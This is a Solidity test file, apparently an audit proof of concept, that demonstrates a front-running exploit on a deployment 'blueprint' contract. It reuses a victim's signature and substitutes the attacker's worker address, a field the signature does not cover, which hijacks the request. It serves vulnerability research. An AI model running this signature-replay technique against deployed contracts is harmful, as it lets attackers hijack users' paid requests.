// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_225_L03_r2 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;
    string internal constant PROP = "proposal";
    string internal constant URL = "app.crestal.network";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = vm.addr(PK);
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _beforeProbe(address victim) private {
        bytes32 pidBefore = keccak256("before");
        vm.prank(victim);
        bytes32 reqBefore = blueprint.createProjectIDAndDeploymentRequest(pidBefore, PROP, URL);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "before probe failed");
    }

    function exploit() internal override {
        _setup();

        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _beforeProbe(victim);

        bytes32 pid = projectId;
        bytes memory sig = _sign(pid, PROP, URL);

        // Attacker substitutes privateWorkerAddress with their own address.
        // The signature does not cover privateWorkerAddress, so this succeeds and
        // the request is recorded as Pickup with deployWorkerAddr = attacker.
        vm.prank(attacker);
        bytes32 req = blueprint.createAgentWithTokenWithSig(
            pid, PROP, attacker, URL, address(mockToken), sig
        );

        // Legitimate worker can no longer pick up the victim's deployment request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertFalse(okAfter, "deployment request was not hijacked");
    }
}

